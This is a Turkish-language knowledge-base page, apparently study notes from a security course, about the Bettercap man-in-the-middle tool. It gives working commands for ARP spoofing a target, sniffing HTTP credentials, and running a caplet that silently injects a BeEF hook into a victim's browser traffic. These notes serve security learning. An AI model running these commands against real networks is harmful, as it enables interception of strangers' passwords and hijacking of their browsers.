---
baslik: "Bettercap"
etiketler: [arac, bettercap, mitm, ag-guvenligi, js-enjeksiyonu, sniff]
kategori: varlik
olusturulma: 2026-04-08
guncelleme: 2026-04-10
kaynak_sayisi: 7
ilgili_kaynaklar: [118 JS Enjeksiyonu.txt, 64 Bettercap Giriş.txt, 66 Parolaları Ele Geçirmek.txt, 61 ARP Poison.txt, 65 ARP Spoof.txt, 67 HTTPS.txt, 68 Caplet Değiştirmek.txt]
---

# Bettercap

**Bettercap**, Man-In-The-Middle (Ortadaki Adam / MITM) siber güvenlik saldırılarını otomatize eden, oldukça modüler, güçlü bir açık kaynaklı ağ istihbarat ve manipülasyon aracıdır. Sıklıkla desteği biten (obsolete) MITMf (Man in the Middle Framework) yerine güncel bir standart olarak kullanılır.

Çalışma prensibi gereği bir alt ağ (local network) içerisindeki cihazların paketlerini (Trafik) yakalar, düzenler, sahte yanıtlar gönderir veya belirli eylemleri tetikleyebilir.

## Kullanım Ve "Caplets" Mantığı
Terminal üzerinden çalıştırıldığında kendine ait bağımsız bir interaktif konsol sunar `(bettercap -iface eth0)`. 
Bu sayede modülleri tek tek açıp kapatabilirsiniz (ör. `arp.spoof on`, `net.probe on`).

**Caplets:** 
Zaman kazanmak için bir script dosyası (`.cap`) hazırlanabilir. Daha önceden tanımlanmış eylemler ve komut dosyaları tek tıkla çalıştırılır.  
*(Örn: Hedefi seç, ARP Spoofing yap, HTTP trafiği yakaladığında kod manipülasyonu sağla - [[javascript-enjeksiyonu]])*

Örnek Bir Caplet Çağrısı:
```bash
bettercap -iface eth0 -caplet /usr/share/bettercap/caplets/beef_custom.cap
```

Yukarıdaki script, belirli bir hedefin trafiğine sızıp [[beef]] kancasını sessizce o ağdaki kişiye iğneler.

## ARP Spoofing & Sniffing Modülü

Bettercap'in en temel kullanım senaryosu [[arp]] zehirlemesi ve trafik dinlemedir:

```bash
# Bettercap'i başlat
bettercap -iface eth0

# ARP Spoofing parametreleri
set arp.spoof.fullduplex true
set arp.spoof.targets <hedef_ip>
arp.spoof on

# Trafik dinleme
net.sniff on
```

- `fullduplex true`: Hem hedefe hem modeme sahte ARP göndererek tam [[ortadaki-adam-saldirisi]] sağlar
- `net.sniff on`: HTTP trafiğindeki kullanıcı adı ve parolaları otomatik yakalar
- HTTPS trafiğindeki veriler şifrelidir ve okunamaz

## İlgili Sayfalar
- [[arp]] — ARP Spoofing zafiyeti
- [[ortadaki-adam-saldirisi]] — Bettercap'in temel saldırı senaryosu
- [[javascript-enjeksiyonu]] — Bettercap'ın HTML trafiklerini manipüle etmesi mekanizması.
- [[beef]] — Bettercap üzerinden bulaştırılan sömürü platformu.
- [[wireshark]] — Alternatif paket analiz aracı
